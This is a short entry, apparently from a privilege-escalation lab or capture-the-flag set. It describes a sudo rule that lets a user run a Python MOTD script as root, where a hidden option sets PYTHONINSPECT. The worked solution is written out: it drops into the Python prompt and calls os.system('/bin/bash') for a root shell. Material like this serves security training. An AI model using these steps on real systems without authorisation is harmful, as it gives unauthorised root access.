**Level**: Hard
**Sudo Rule**: `localuser20    ALL=(ALL) NOPASSWD: /usr/local/bin/motd.py`

**Notes**: This is made exploitable by an undocumented command line feature of the script that allows for setting arbitrary environment variables. The PYTHONINSPECT variable is set using this feature. And when the script finishes executing, the script drops into a python shell. Arbitrary python code can be run from here, including shelling out to root.

Solution:
```
sudo -l
cat /usr/local/bin/motd.py
sudo /usr/local/bin/motd.py -e PYTHONINSPECT=x
asdf
y


PROMPT:
>>> import os
>>> os.system("/bin/bash")
id

```